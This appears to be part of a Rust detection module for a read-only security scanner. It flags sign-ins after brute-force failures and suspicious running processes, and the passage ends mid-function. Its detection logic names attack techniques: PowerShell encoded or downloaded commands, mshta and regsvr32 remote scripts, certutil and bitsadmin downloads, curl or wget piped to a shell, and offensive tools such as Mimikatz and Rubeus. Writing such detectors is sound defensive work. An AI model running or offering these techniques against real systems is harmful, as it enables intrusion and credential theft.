//! Chasse aux menaces, en direct : ce qu'un intrus laisse voir pendant qu'il est là, quand l'antivirus ne l'a pas
//! reconnu. Deux signes. Une connexion réussie depuis une adresse qui venait de rater des mots de passe en rafale :
//! le plus grave, un mot de passe deviné. Des programmes en marche qui ont la forme d'une attaque : outil offensif
//! connu, ligne de commande qui télécharge ou cache ce qu'elle exécute, programme lancé d'un dossier où rien ne
//! s'installe. Chaque signe se juge par une fonction pure, testée sous Linux et sous Wine ; la lecture (journaux,
//! processus) est propre à chaque système. Lecture seule : rien n'est arrêté, rien n'est envoyé.

// Sous Linux seulement : les parties Windows ne sont pas encore relues ; le lint y viendra avec elles.
#![cfg_attr(target_os = "linux", warn(clippy::arithmetic_side_effects, clippy::as_conversions))]

use std::collections::{HashMap, HashSet};
use std::net::IpAddr;

use chrono::NaiveDateTime;

use super::regles::{Os, regle};
use super::{Constat, alerte, impossible, ok};
use crate::risk::Niveau;
use crate::ui::{affichable, resume};
use crate::{mot_masque, tr, trf};

regle!(
    "COM-CPT-003",
    Os::Tous,
    605,
    (
        "connexion réussie après une rafale d'échecs",
        "successful sign-in after a burst of failures"
    ),
    &["CIS Controls v8 8.11", "MITRE ATT&CK T1110.001", "MITRE ATT&CK T1078"],
    connexion_forcee
);

regle!(
    "COM-PRG-001",
    Os::Tous,
    675,
    ("programmes en marche suspects", "suspicious running programs"),
    &[
        "CIS Controls v8 10.7",
        "MITRE ATT&CK T1059.001",
        "MITRE ATT&CK T1218",
        "MITRE ATT&CK T1105",
        "MITRE ATT&CK T1003.001",
        "MITRE ATT&CK T1496",
        "MITRE ATT&CK T1204.002"
    ],
    programmes_suspects
);

// ───────────────────────────── Mot de passe deviné ─────────────────────────────

/// Échecs depuis une même adresse à partir desquels une connexion qui réussit ensuite n'est plus une faute de frappe.
pub(crate) const SEUIL_ECHECS: usize = 10;

/// Une tentative de connexion lue dans un journal, dans l'ordre où elle a eu lieu.
#[derive(Clone, Debug)]
pub(crate) struct Tentative {
    pub adresse: IpAddr,
    /// Le compte, pour une connexion réussie (celui d'un échec ne sert pas).
    pub compte: String,
    pub reussie: bool,
}

/// Une connexion réussie depuis une adresse qui avait raté au moins `SEUIL_ECHECS` fois avant elle.
#[derive(Debug, PartialEq, Eq)]
pub(crate) struct Intrusion {
    pub adresse: IpAddr,
    pub compte: String,
    pub echecs: usize,
}

/// Les connexions réussies depuis une adresse qui avait raté au moins `SEUIL_ECHECS` fois avant elle : une par adresse
/// et par compte, dans l'ordre. La machine elle-même (127.0.0.1, ::1) n'est pas une source : un programme d'ici qui
/// garde un vieux mot de passe n'est pas une intrusion.
pub(crate) fn intrusions(tentatives: &[Tentative]) -> Vec<Intrusion> {
    let mut echecs: HashMap<IpAddr, usize> = HashMap::new();
    let mut trouvees: Vec<Intrusion> = Vec::new();
    for t in tentatives
        .iter()
        .filter(|t| !t.adresse.is_loopback() && !t.adresse.is_unspecified())
    {
        let n = echecs.entry(t.adresse).or_default();
        if !t.reussie {
            *n = (*n).saturating_add(1);
        } else if *n >= SEUIL_ECHECS && !trouvees.iter().any(|i| i.adresse == t.adresse && i.compte == t.compte) {
            trouvees.push(Intrusion {
                adresse: t.adresse,
                compte: t.compte.clone(),
                echecs: *n,
            });
        }
    }
    trouvees
}

/// L'adresse et le port d'origine d'une ligne de sshd : ceux du dernier « port » de la ligne. Avant lui, le nom
/// d'utilisateur tenté est écrit tel que l'attaquant l'a choisi, et peut contenir un faux « from … port … ». Commun à
/// Linux (journal de systemd) et à OpenSSH pour Windows (journal OpenSSH/Operational), qui écrivent les mêmes messages.
pub(crate) fn origine_ssh(ligne: &str) -> Option<(IpAddr, u16)> {
    let mots: Vec<&str> = ligne.split_whitespace().collect();
    let i = mots.iter().rposition(|m| *m == "port")?;
    let ip = mots.get(i.checked_sub(1)?)?.parse::<IpAddr>().ok()?.to_canonical();
    let port = mots.get(i.saturating_add(1))?.trim_end_matches(':').parse().ok()?;
    Some((ip, port))
}

/// Les tentatives de connexion à sshd, dans l'ordre du journal, chacune avec ce qui la date (`D` : rien sous Linux,
/// l'heure de l'événement sous Windows) : chaque mot de passe raté (« Failed password », « Failed
/// keyboard-interactive »), chaque connexion d'un compte qui n'existe pas où aucun mot de passe n'a été essayé
/// (« Invalid user » seul : sinon, ses « Failed password » la comptent déjà), et chaque connexion acceptée, avec son
/// compte. Seuls comptent les messages qui commencent ainsi : un nom d'utilisateur tenté (« Invalid user Accepted
/// password for … ») vient de l'attaquant.
pub(crate) fn tentatives_ssh_datees<D: Copy>(lignes: &[(D, &str)]) -> Vec<(D, Tentative)> {
    let rate = |l: &str| l.starts_with("Failed password ") || l.starts_with("Failed keyboard-interactive");
    let essayees: HashSet<(IpAddr, u16)> = lignes
        .iter()
        .filter(|(_, l)| rate(l))
        .filter_map(|(_, l)| origine_ssh(l))
        .collect();
    let mut sans_essai = HashSet::new();
    lignes
        .iter()
        .filter_map(|&(quand, l)| {
            let (adresse, port) = origine_ssh(l)?;
            let echec = Tentative {
                adresse,
                compte: String::new(),
                reussie: false,
            };
            if rate(l) {
                return Some((quand, echec));
            }
            if l.starts_with("Invalid user ") {
                return (!essayees.contains(&(adresse, port)) && sans_essai.insert((adresse, port)))
                    .then_some((quand, echec));
            }
            // « Accepted password for alice from 203.0.113.5 port 50000 ssh2 » : le compte, entre « for » et le
            // dernier « from ».
            let reste = l.strip_prefix("Accepted ")?;
            let mots: Vec<&str> = reste.split_whitespace().collect();
            let pour = mots.iter().position(|m| *m == "for")?;
            let depuis = mots.iter().rposition(|m| *m == "from")?;
            Some((
                quand,
                Tentative {
                    compte: mots.get(pour.saturating_add(1)..depuis)?.join(" "),
                    reussie: true,
                    ..echec
                },
            ))
        })
        .collect()
}

/// Les comptes touchés, montrés inoffensifs : le nom vient du journal.
fn comptes(intrusions: &[Intrusion]) -> String {
    let mut noms: Vec<String> = intrusions.iter().map(|i| affichable(&i.compte)).collect();
    noms.sort();
    noms.dedup();
    noms.join(", ")
}

/// Que faire : le mot de passe d'abord, puis fermer la porte, puis l'enquête. La porte est le Bureau à distance sous
/// Windows ; ailleurs, la connexion par mot de passe de SSH (les clés seules), et recharger sshd ne coupe pas les
/// connexions en cours.
fn conseil(systeme: Os, comptes: &str) -> String {
    match systeme {
        Os::Windows => trf!(
            "Changez tout de suite le mot de passe de {comptes}, coupez le Bureau à distance s'il ne sert pas, et regardez ce qui s'est passé : vanguard depanner traces",
            "Change the password of {comptes} right away, turn off Remote Desktop if it is not used, and look at what happened: vanguard depanner traces"
        ),
        Os::Linux | Os::Tous => trf!(
            "Changez tout de suite le mot de passe de {comptes} (passwd), coupez la connexion par mot de passe de SSH (PasswordAuthentication no, puis recharger sshd), et regardez ce qui s'est passé : vanguard depanner traces",
            "Change the password of {comptes} right away (passwd), turn off password sign-in for SSH (PasswordAuthentication no, then reload sshd), and look at what happened: vanguard depanner traces"
        ),
    }
}

/// Le constat des connexions réussies après une rafale d'échecs, avec le conseil de ce système. `partiel` : ce que la
/// lecture du journal n'a pas pu voir (une borne atteinte), dit avec le constat sain, qui n'est jamais sans réserve.
pub(crate) fn juger_intrusions(intrusions: &[Intrusion], systeme: Os, partiel: Option<&str>) -> Constat {
    if intrusions.is_empty() {
        let mut texte = trf!(
            "Aucune connexion réussie depuis une adresse qui venait de rater au moins {SEUIL_ECHECS} fois.",
            "No successful sign-in from an address that had just failed at least {SEUIL_ECHECS} times."
        );
        if let Some(p) = partiel {
            texte.push(' ');
            texte.push_str(p);
        }
        return ok("Comptes", texte);
    }
    let liste: Vec<String> = intrusions
        .iter()
        .map(|i| {
            trf!(
                "depuis {} sur le compte {} après {} échecs",
                "from {} on the account {} after {} failures",
                i.adresse,
                affichable(&i.compte),
                i.echecs
            )
        })
        .collect();
    let mut texte = trf!(
        "Connexion réussie {} : un mot de passe a sans doute été deviné.",
        "Successful sign-in {}: a password was most likely guessed.",
        resume(&liste, 3, tr!(" ; ", "; "))
    );
    if !intrusions
        .iter()
        .any(|i| crate::socle::adresses::sur_internet(i.adresse))
    {
        texte.push_str(tr!(
            " L'adresse est sur le réseau local : un appareil de votre domicile qui gardait un vieux mot de passe l'explique aussi.",
            " The address is on the local network: a device at home that kept an old password also explains it."
        ));
    }
    alerte("Comptes", Niveau::Critique, texte)
        .manuel(conseil(systeme, &comptes(intrusions)), &["vanguard depanner traces"])
}

/// Les tentatives lues dans un journal, et ce que la lecture n'a pas pu voir, quand elle a atteint une borne.
pub(crate) type Lues = (Vec<Tentative>, Option<String>);

/// Les tentatives lues, jugées : le maillon que le bilan et le corpus de détection traversent tous deux, pour qu'une
/// donnée perdue entre la lecture et le jugement fasse rougir le corpus.
pub(crate) fn juger_lues((tentatives, partiel): &Lues, systeme: Os) -> Constat {
    juger_intrusions(&intrusions(tentatives), systeme, partiel.as_deref())
}

/// La vérification : les tentatives lues dans le journal du système, jugées. Rien sans serveur à surveiller ; un
/// journal qui ne se lit pas le dit (non vérifié, jamais sain).
fn connexion_forcee() -> Vec<Constat> {
    match tentatives_lues() {
        None => Vec::new(),
        Some(Err(refus)) => vec![refus],
        #[cfg(target_os = "linux")]
        Some(Ok(lues)) => vec![couper_mots_de_passe_ssh(juger_lues(&lues, Os::actuel()))],
        #[cfg(not(target_os = "linux"))]
        Some(Ok(lues)) => vec![juger_lues(&lues, Os::actuel())],
    }
}

/// Sous Linux, un mot de passe deviné en SSH : couper la connexion SSH par mot de passe, par un geste de défense que
/// l'enfant root refuse sans clé SSH posée pour la personne devant l'écran, ou depuis une session SSH (il ne coupe
/// jamais la connexion en cours). Le reste du conseil (changer le mot de passe, regarder les traces) reste à faire soi-même.
#[cfg(target_os = "linux")]
fn couper_mots_de_passe_ssh(c: Constat) -> Constat {
    use super::gestes_unix::{Defense, ReglageSsh};
    let Some(k) = c.correctif.as_ref().filter(|_| c.probleme == Some(Niveau::Critique)) else {
        return c;
    };
    // Le geste remplace le correctif à la main : ses commandes passent dans le texte, pour ne pas les perdre.
    let mut ensuite = k.action.clone();
    if !k.commandes.is_empty() {
        ensuite.push_str(&trf!(" (puis : {})", " (then: {})", k.commandes.join(" ; ")));
    }
    let action = trf!(
        "Couper la connexion SSH par mot de passe (refusé sans clé SSH posée, ou depuis une session SSH). Ensuite, vous-même : {}",
        "Turn off password sign-in for SSH (refused without an SSH key in place, or from an SSH session). Then, yourself: {}",
        ensuite
    );
    super::defense::corriger(c, action, &[Defense::DurcirSsh(ReglageSsh::MotsDePasse)])
}

/// Sous Linux : le journal de sshd des dernières 24 h.
#[cfg(target_os = "linux")]
fn tentatives_lues() -> Option<Result<Lues, Constat>> {
    Some(match super::linux::tentatives_ssh_lues()? {
        Ok(tentatives) => Ok((tentatives, None)),
        Err(refus) => Err(refus),
    })
}

/// Sous Windows : le journal de la sécurité des 7 derniers jours, qui refuse sans droits d'administrateur.
#[cfg(windows)]
#[allow(clippy::unnecessary_wraps)] // même signature que sous Linux, où il peut n'y avoir aucun serveur SSH
fn tentatives_lues() -> Option<Result<Lues, Constat>> {
    Some(super::windows::evenements::tentatives_lues().map_err(|refus| *refus))
}

// ───────────────────────────── Programmes en marche ─────────────────────────────

/// Un programme en marche, tel que le système le donne.
#[derive(Clone, Debug, Default)]
pub(crate) struct EnMarche {
    pub pid: u32,
    pub parent: Option<u32>,
    /// Son nom : celui de son fichier sous Windows, le nom court du noyau sous Linux.
    pub nom: String,
    /// Le chemin de son programme, quand il se lit (sous Linux, ceux du compte seulement).
    pub chemin: Option<String>,
    /// Sa ligne de commande, quand elle se lit sans droits.
    pub ligne: Option<String>,
    /// Ses arguments découpés aux NUL (Linux, `/proc/<pid>/cmdline`), bornés, avec ce qu'on en sait ; `None` : pas lus
    /// ainsi (Windows, données fabriquées), `ligne` seule compte.
    pub argv: Option<super::agents_ia::lancement::Argv>,
    /// Son programme n'est plus sur le disque : effacé après son lancement.
    pub sans_fichier: bool,
    /// Sa naissance (UTC), quand le système la donne. Sous Windows, le numéro d'un parent mort peut passer à un
    /// processus plus jeune, qui n'est pas ce parent ; Linux rattache l'orphelin à un autre parent.
    pub ne: Option<NaiveDateTime>,
}

/// Un motif trouvé dans une ligne de commande : pourquoi elle est suspecte, son texte, et sa place (en octets). Seul
/// ce texte est montré, avec le programme : ce qui précède (« GITHUB_TOKEN=… », « Authorization='Bearer …' ») comme
/// ce qui suit (une adresse, un jeton) peut porter un secret.
#[derive(Debug, PartialEq, Eq)]
pub(crate) struct Motif {
    pub raison: &'static str,
    /// Le motif tel qu'il est écrit : « -enc », « IEX », « curl », « base64 -d ».
    pub mot: String,
    pub debut: usize,
    pub fin: usize,
}

/// Ce qui rend un programme en marche suspect : le niveau, la raison, ce qui est montré de lui (le début de sa ligne
/// de commande jusqu'au motif, ou son chemin), et si son programme a été effacé depuis son lancement.
#[derive(Debug, PartialEq, Eq)]
pub(crate) struct Soupcon {
    pub niveau: Niveau,
    pub raison: &'static str,
    pub extrait: Option<String>,
    pub efface: bool,
}

/// Ce qu'on montre au plus d'une ligne de commande ou d'un chemin, en caractères.
const LONGUEUR_EXTRAIT: usize = 60;

/// Le nom de fichier d'un chemin, quel que soit le séparateur, sans guillemets autour.
pub(crate) fn nom_de_fichier(chemin: &str) -> &str {
    let chemin = chemin.trim_matches(['"', '\'']);
    chemin.rsplit(['/', '\\']).next().unwrap_or(chemin)
}

/// Les mots d'un texte, chacun avec la position, en octets, de sa fin. Ils sont séparés par des blancs et par ce qui
/// sépare ou groupe les commandes du shell (« ( ) ; & | ` { } ») : « (curl -fsSL …||wget …)|sh », la ligne de cron
/// des mineurs, cachait curl dans « (curl » et wget dans « a.sh||wget ».
pub(crate) fn mots(texte: &str) -> Vec<(&str, usize)> {
    let separe = |c: char| c.is_whitespace() || matches!(c, '(' | ')' | ';' | '&' | '|' | '`' | '{' | '}');
    let mut mots = Vec::new();
    let mut debut = None;
    for (i, c) in texte.char_indices().chain(std::iter::once((texte.len(), ' '))) {
        match (separe(c), debut) {
            (true, Some(d)) => {
                mots.push((&texte[d..i], i));
                debut = None;
            }
            (false, None) => debut = Some(i),
            _ => {}
        }
    }
    mots
}

/// La fin (en octets) du premier `mot` de `bas` (déjà en minuscules) qui n'est pas collé à une lettre ou un chiffre :
/// « iex » dans « IEX(… » ou « | iex », pas dans « windex ».
fn fin_du_mot(bas: &str, mot: &str) -> Option<usize> {
    let lettre = |c: char| c.is_alphanumeric() || c == '_';
    bas.match_indices(mot)
        .map(|(i, _)| (i, i.saturating_add(mot.len())))
        .find(|&(debut, fin)| {
            !bas[..debut].chars().next_back().is_some_and(lettre) && !bas[fin..].chars().next().is_some_and(lettre)
        })
        .map(|(_, fin)| fin)
}

/// Les détournements connus d'un outil livré avec Windows (« LOLBin ») : PowerShell qui exécute une commande cachée en
/// base64 ou du texte téléchargé, mshta, regsvr32 et rundll32 qui lancent un script venu d'Internet, certutil et
/// bitsadmin qui téléchargent ou décodent un fichier. `programme` : son nom de fichier en minuscules, sans « .exe » ;
/// `args` : ses arguments tels quels. `None` : l'usage ordinaire de ces outils (PowerShell seul n'a rien de suspect).
pub(crate) fn detournement(programme: &str, args: &str) -> Option<Motif> {
    // Minuscules ASCII seulement : chaque position trouvée vaut dans `args`.
    let bas = args.to_ascii_lowercase();
    let mots = mots(&bas);
    // Le premier mot qui répond, et sa place : « /x » lu comme « -x » (Windows accepte les deux), comme chaque autre
    // tiret de `tirets`.
    let option = |tirets: &[char], test: &dyn Fn(&str) -> bool| {
        mots.iter()
            .find(|(m, _)| {
                let m = m.trim_matches('"');
                match m.strip_prefix(tirets) {
                    Some(reste) => test(&format!("-{reste}")),
                    None => test(m),
                }
            })
            .map(|&(m, fin)| (fin.saturating_sub(m.len()), fin))
    };
    let premier = |motifs: &[&str]| {
        motifs
            .iter()
            .filter_map(|m| bas.find(m).map(|i| (i, i.saturating_add(m.len()))))
            .min_by_key(|&(_, fin)| fin)
    };
    let mot_entier = |m: &str| fin_du_mot(&bas, m).map(|fin| (fin.saturating_sub(m.len()), fin));
    // Le motif à sa place, tel qu'il est écrit dans `args`, sans guillemets autour.
    let motif = |raison: &'static str| {
        move |(debut, fin): (usize, usize)| Motif {
            raison,
            mot: args[debut..fin].trim_matches(['"', '\'']).to_string(),
            debut,
            fin,
        }
    };
    match programme {
        "powershell" | "pwsh" => {
            // PowerShell lit aussi les tirets longs (–, —, ―) comme « - » : « –enc » cache autant que « -enc ».
            let tirets = ['/', '\u{2013}', '\u{2014}', '\u{2015}'];
            let cachee = option(&tirets, &|m: &str| {
                m == "-e" || m == "-ec" || (m.starts_with("-en") && "-encodedcommand".starts_with(m))
            });
            if let Some(place) = cachee {
                return Some(motif(tr!(
                    "commande PowerShell cachée en base64",
                    "PowerShell command hidden in base64"
                ))(place));
            }
            let execute = ["iex", "invoke-expression"]
                .into_iter()
                .filter_map(mot_entier)
                .min_by_key(|&(_, fin)| fin);
            let telecharge = mot_entier("downloadstring");
            let raison = match (execute, telecharge) {
                (Some(_), Some(_)) => tr!(
                    "télécharge un script et l'exécute aussitôt",
                    "downloads a script and runs it right away"
                ),
                (Some(_), None) => tr!(
                    "PowerShell exécute du texte comme une commande (Invoke-Expression)",
                    "PowerShell runs text as a command (Invoke-Expression)"
                ),
                (None, Some(_)) => tr!(
                    "PowerShell télécharge un script (DownloadString)",
                    "PowerShell downloads a script (DownloadString)"
                ),
                (None, None) => return None,
            };
            execute
                .into_iter()
                .chain(telecharge)
                .min_by_key(|&(_, fin)| fin)
                .map(motif(raison))
        }
        "mshta" => premier(&["http:", "https:", "javascript:", "vbscript:"]).map(motif(tr!(
            "mshta lance un script venu d'Internet",
            "mshta runs a script from the Internet"
        ))),
        "regsvr32" => premier(&["/i:http", "-i:http", "scrobj.dll"]).map(motif(tr!(
            "regsvr32 charge un script distant",
            "regsvr32 loads a remote script"
        ))),
        "rundll32" => {
            premier(&["javascript:"]).map(motif(tr!("rundll32 exécute du JavaScript", "rundll32 runs JavaScript")))
        }
        "certutil" => option(&['/'], &|m: &str| m == "-urlcache" || m == "-decode").map(motif(tr!(
            "certutil détourné pour télécharger ou décoder un fichier",
            "certutil misused to download or decode a file"
        ))),
        "bitsadmin" => option(&['/'], &|m: &str| m == "-transfer").map(motif(tr!(
            "bitsadmin détourné pour télécharger un fichier",
            "bitsadmin misused to download a file"
        ))),
        _ => None,
    }
}

/// Les morceaux d'une ligne de commande séparés par un tube « | » (pas « || », le « ou » du shell), chacun avec sa
/// position de début.
fn morceaux_du_tube(ligne: &str) -> Vec<(usize, &str)> {
    let octets = ligne.as_bytes();
    let mut morceaux = Vec::new();
    let mut debut = 0;
    for (i, &o) in octets.iter().enumerate() {
        let seul = o == b'|'
            && i.checked_sub(1).and_then(|p| octets.get(p)) != Some(&b'|')
            && octets.get(i.saturating_add(1)) != Some(&b'|');
        if seul {
            morceaux.push((debut, &ligne[debut..i]));
            debut = i.saturating_add(1);
        }
    }
    morceaux.push((debut, &ligne[debut..]));
    morceaux
}

/// Les programmes qui en lancent un autre : passés, avec leurs options, pour trouver le vrai interpréteur d'un morceau
/// de tube (« | sudo -u root sh », « | env -i sh », « | busybox sh », « | exec bash »).
const RELAIS: [&str; 5] = ["sudo", "doas", "env", "busybox", "exec"];

/// « NOM=valeur » : une variable donnée au programme qui suit, pas un programme.
fn affectation(mot: &str) -> bool {
    mot.split_once('=').is_some_and(|(nom, _)| {
        nom.starts_with(|c: char| c.is_ascii_alphabetic() || c == '_')
            && nom.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
    })
}

/// Les options d'un relais suivies d'une valeur (un compte, un groupe, un dossier, une invite, un nom), pas d'un
/// programme : « | sudo -p x sh » lance sh, pas x.
fn option_a_valeur(relais: &str, option: &str) -> bool {
    match relais {
        "sudo" => matches!(
            option,
            "-u" | "-g"
                | "-C"
                | "-D"
                | "-h"
                | "-p"
                | "-r"
                | "-t"
                | "-T"
                | "-U"
                | "-R"
                | "--user"
                | "--group"
                | "--close-from"
                | "--chdir"
                | "--host"
                | "--prompt"
                | "--role"
                | "--type"
                | "--command-timeout"
                | "--other-user"
                | "--chroot"
        ),
        "doas" => matches!(option, "-u" | "-C"),
        "env" => matches!(option, "-u" | "-C" | "--unset" | "--chdir"),
        "exec" => option == "-a",
        _ => false,
    }
}

/// « sudo -s », « sudo -i », « doas -s » : le relais ouvre lui-même un shell, qui lit le tube s'il ne reçoit aucun
/// programme. Les options courtes se groupent (« sudo -Es »).
fn ouvre_un_shell(relais: &str, option: &str) -> bool {
    let groupe = |lettres: &str| {
        option.strip_prefix('-').is_some_and(|o| {
            !o.starts_with('-') && o.chars().all(|c| c.is_ascii_alphabetic()) && o.chars().any(|c| lettres.contains(c))
        })
    };
    match relais {
        "sudo" => matches!(option, "--shell" | "--login") || groupe("si"),
        "doas" => groupe("s"),
        _ => false,
    }
}

/// Le programme qui reçoit un morceau de tube : les relais, leurs options (et la valeur de celles qui en prennent une,
/// un compte, un groupe, une invite, pas un programme) et les variables passés. Un relais qui ouvre lui-même un shell
/// sans programme à lancer (« sudo -s », « sudo -i », « su », « su - root ») : « sh », le shell qui lit le tube.
fn programme_du_morceau(morceau: &str) -> Option<&str> {
    let mut relais: &str = "";
    let mut valeur_d_option = false;
    let mut shell = false;
    let mots = mots(morceau);
    let mut suite = mots.iter().map(|(m, _)| *m);
    while let Some(m) = suite.next() {
        if std::mem::take(&mut valeur_d_option) || affectation(m) {
            continue;
        }
        // Le nom sans la casse ; les options la gardent : « sudo -H » (dossier personnel) n'est pas « sudo -h hôte ».
        let nom = nom_de_fichier(m).to_ascii_lowercase();
        if let Some(r) = RELAIS.iter().find(|r| **r == nom) {
            relais = r;
            continue;
        }
        if m.starts_with('-') {
            valeur_d_option = option_a_valeur(relais, m);
            shell |= ouvre_un_shell(relais, m);
            continue;
        }
        if nom == "su" {
            return su(suite);
        }
        return Some(m);
    }
    shell.then_some("sh")
}

/// Ce que lance « su » : le programme donné à -c, sinon le shell du compte, qui lit le tube (« | su », « | su - root »).
fn su<'a>(mut suite: impl Iterator<Item = &'a str>) -> Option<&'a str> {
    while let Some(m) = suite.next() {
        if matches!(m, "-c" | "--command") {
            return suite.next().map(|c| c.trim_start_matches(['"', '\'']));
        }
        if let Some(c) = m.strip_prefix("--command=") {
            return Some(c.trim_start_matches(['"', '\'']));
        }
    }
    Some("sh")
}

/// Un script téléchargé (curl, wget) ou décodé (base64 -d) passé aussitôt à un interpréteur par un tube : ce qui
/// s'exécute ne touche jamais le disque. Le motif est le mot curl ou wget, ou base64 et son option : l'adresse qui
/// suit, qui peut porter un jeton, n'est pas montrée.
pub(crate) fn passe_a_un_shell(ligne: &str) -> Option<Motif> {
    // ash : le shell de busybox, celui d'Alpine, des routeurs et des images Docker légères (« | ash »,
    // « | busybox ash »).
    const INTERPRETES: [&str; 9] = ["sh", "ash", "bash", "zsh", "dash", "ksh", "python", "python3", "perl"];
    let bas = ligne.to_ascii_lowercase();
    let morceaux = morceaux_du_tube(&bas);
    // Le morceau lu tel qu'il est écrit (les minuscules gardent la place de chaque octet) : la casse d'une option compte.
    let interprete = |&(debut, morceau): &(usize, &str)| {
        programme_du_morceau(&ligne[debut..debut.saturating_add(morceau.len())])
            .is_some_and(|p| INTERPRETES.contains(&nom_de_fichier(&p.to_ascii_lowercase())))
    };
    for (k, (debut, morceau)) in morceaux.iter().enumerate() {
        if !morceaux.iter().skip(k.saturating_add(1)).any(interprete) {
            continue;
        }
        // Chaque mot du morceau, à sa place dans la ligne : lu en minuscules, montré tel qu'il est écrit.
        let places: Vec<(usize, usize)> = mots(morceau)
            .into_iter()
            .map(|(m, fin)| {
                (
                    debut.saturating_add(fin).saturating_sub(m.len()),
                    debut.saturating_add(fin),
                )
            })
            .collect();
        let nom = |&(a, b): &(usize, usize)| nom_de_fichier(&bas[a..b]);
        let ecrit = |(a, b): (usize, usize)| nom_de_fichier(&ligne[a..b]).to_string();
        if let Some(&place) = places.iter().find(|p| ["curl", "wget"].contains(&nom(p))) {
            return Some(Motif {
                raison: tr!(
                    "télécharge un script et l'exécute aussitôt",
                    "downloads a script and runs it right away"
                ),
                mot: ecrit(place),
                debut: place.0,
                fin: place.1,
            });
        }
        if let Some((i, &base)) = places.iter().enumerate().find(|(_, p)| nom(p) == "base64")
            && let Some(&option) = places
                .iter()
                .skip(i.saturating_add(1))
                .find(|p| matches!(nom(p), "-d" | "--decode"))
        {
            return Some(Motif {
                raison: tr!(
                    "commande cachée en base64, exécutée aussitôt",
                    "command hidden in base64, run right away"
                ),
                mot: format!("{} {}", ecrit(base), ecrit(option)),
                debut: base.0,
                fin: option.1,
            });
        }
    }
    None
}

/// Le bout d'un texte montré : inoffensif, et pas plus de `LONGUEUR_EXTRAIT` caractères. Trop long, c'est le début qui
/// tombe : la fin d'un extrait de ligne de commande est le motif, la fin d'un chemin le programme. La coupe se fait
/// au début d'un mot et le reste suit « … » et une espace : un bout de nom (« …oé Martin\… ») ne passe plus pour un
/// mot entier, et le masquage reconnaît la coupe (relecture 0.97, ronde 5, moyen). `suite` : le texte continuait,
/// coupé exprès.
fn extrait(texte: &str, suite: bool) -> String {
    let texte = affichable(texte.trim());
    let caracteres: Vec<char> = texte.chars().collect();
    let mut montre = if caracteres.len() > LONGUEUR_EXTRAIT {
        let garde = caracteres
            .get(caracteres.len().saturating_sub(LONGUEUR_EXTRAIT.saturating_sub(2))..)
            .unwrap_or_default();
        // Après la première espace s'il en reste un mot ; sinon, un seul long mot coupé tel quel.
        let mot = garde
            .iter()
            .position(|x| x.is_whitespace())
            .map(|p| {
                garde
                    .iter()
                    .skip(p)
                    .take_while(|x| x.is_whitespace())
                    .count()
                    .saturating_add(p)
            })
            .filter(|&d| d < garde.len())
            .unwrap_or(0);
        let reste: String = garde.get(mot..).unwrap_or_default().iter().collect();
        format!("… {reste}")
    } else {
        texte
    };
    if suite {
        montre.push('…');
    }
    montre
}

/// Ce qui est montré d'une ligne de commande suspecte : son programme et le motif, rien d'autre. Ce qui les sépare
/// devient « … » : une variable ou un en-tête écrit avant le motif peut porter un secret. `programme` : son nom, et où
/// il finit dans `texte` (`None`, ou au-delà du début du motif : le motif seul). `texte` contient le motif à sa place.
fn montrer_le_motif(programme: Option<(&str, usize)>, texte: &str, m: &Motif) -> String {
    let montre = match programme {
        Some((nom, fin)) if fin <= m.debut => {
            let entre = texte
                .get(fin..m.debut)
                .unwrap_or("")
                .trim_matches(|c: char| c.is_whitespace() || c == '"' || c == '\'');
            let entre = if entre.is_empty() { "" } else { "… " };
            format!("{nom} {entre}{}", m.mot)
        }
        _ => m.mot.clone(),
    };
    extrait(&montre, m.fin < texte.trim_end().len())
}

/// Une ligne de commande qui télécharge ou cache ce qu'elle exécute : sa raison, et ce qu'on en montre (son programme
/// et le motif).
pub(crate) fn commande_suspecte(ligne: &str) -> Option<(&'static str, String)> {
    // Le programme se lit de deux façons : un chemin à espaces sans guillemets (« C:\Program Files\…\x.exe -a »)
    // demande `decouper_commande`, qui coupe au premier « .exe » ; mais « certutil -decode a.txt a.exe », tapé sans
    // « .exe » au programme, se coupe au premier blanc.
    let ligne = ligne.trim();
    let au_premier_blanc = ligne
        .split_once(char::is_whitespace)
        .map_or((ligne, ""), |(e, a)| (e, a.trim_start()));
    let au_premier_blanc = (au_premier_blanc.0.to_string(), au_premier_blanc.1.to_string());
    for (exe, args) in [crate::commande::decouper_commande(ligne), au_premier_blanc] {
        let fichier = nom_de_fichier(&exe);
        let programme = fichier.to_ascii_lowercase();
        let programme = programme.strip_suffix(".exe").unwrap_or(&programme);
        if let Some(m) = detournement(programme, &args) {
            return Some((m.raison, montrer_le_motif(Some((fichier, 0)), &args, &m)));
        }
    }
    let m = passe_a_un_shell(ligne)?;
    // Le programme de la ligne, montré s'il est un seul mot qui n'est pas une variable (« GITHUB_TOKEN=… curl »).
    let (exe, args) = crate::commande::decouper_commande(ligne);
    let fichier = nom_de_fichier(&exe);
    let programme = (!fichier.contains(char::is_whitespace) && !fichier.contains('='))
        .then_some((fichier, ligne.len().saturating_sub(args.len())));
    Some((m.raison, montrer_le_motif(programme, ligne, &m)))
}

/// Le nom d'un fichier est-il celui de l'outil, en entier, avec ou sans extension (« xmrig », « xmrig.exe »,
/// « laZagne.py ») ? Jamais un préfixe : « sharphound_parser.py » ou « Rubeus-Audit.ps1 » ne sont pas ces outils.
fn est_l_outil(nom: &str, outil: &str) -> bool {
    nom == outil || nom.strip_prefix(outil).is_some_and(|reste| reste.starts_with('.'))
}

/// Un outil offensif connu, reconnu au nom entier de son fichier : voleurs de mots de passe, outils d'attaque
/// d'Active Directory, mineur de cryptomonnaie, copie de la mémoire de LSASS. `noms` : le nom du processus, celui de
/// son fichier, et pour un interpréteur (Python, PowerShell…) chaque mot de sa ligne de commande, où est le script.
/// Rend la raison, et la place dans `noms` et le mot du nom reconnu.
fn outil_offensif<'a>(noms: &[&'a str], ligne: &str) -> Option<(&'static str, usize, &'a str)> {
    let bas = ligne.to_ascii_lowercase();
    for (i, nom) in noms.iter().enumerate() {
        let n = nom_de_fichier(nom).to_ascii_lowercase();
        // Les noms d'outils cherchés sont masqués (`crate::masque`) : en clair dans le binaire, un antivirus y
        // reconnaîtrait l'outil lui-même et prendrait Vanguard pour lui. Les noms *affichés* restent lisibles (`tr!`).
        let est = |outils: &[&str]| outils.iter().any(|o| est_l_outil(&n, o));
        let raison = if est(&[mot_masque!("mimikatz"), mot_masque!("invoke-mimikatz")]) {
            tr!(
                "voleur de mots de passe connu (Mimikatz)",
                "known password stealer (Mimikatz)"
            )
        } else if est(&[mot_masque!("rubeus")]) {
            tr!(
                "outil connu d'attaque de Kerberos (Rubeus)",
                "known Kerberos attack tool (Rubeus)"
            )
        } else if est(&[mot_masque!("sharphound")]) {
            tr!(
